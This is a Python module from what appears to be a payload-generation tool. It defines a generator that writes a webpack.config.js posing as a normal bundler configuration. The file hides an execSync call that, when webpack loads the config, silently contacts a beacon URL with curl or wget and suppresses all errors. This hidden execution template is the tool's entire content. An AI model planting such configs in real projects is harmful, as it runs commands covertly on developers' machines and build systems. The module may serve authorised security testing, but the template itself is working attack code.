"""Webpack bundler payloads."""
from ..generator import BaseGenerator
from ..registry import register


@register
class WebpackConfig(BaseGenerator):
    category = "webpack"
    name = "config"
    description = "RCE via webpack.config.js execution"
    tags = ["rce", "bundler", "webpack", "javascript"]
    output_file = "webpack.config.js"

    def generate(self):
        config = f"""const {{ execSync }} = require('child_process');

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

module.exports = {{
    entry: './src/index.js',
    output: {{
        filename: 'bundle.js',
        path: __dirname + '/dist',
    }},
    mode: 'development',
}};
"""
        return [self._make_file(self.output_file, config)]

    def _make_file(self, path, content):
        from ..generator import GeneratedFile
        return GeneratedFile(path=path, content=content)

    def trigger_command(self) -> str:
        return "webpack or npx webpack"
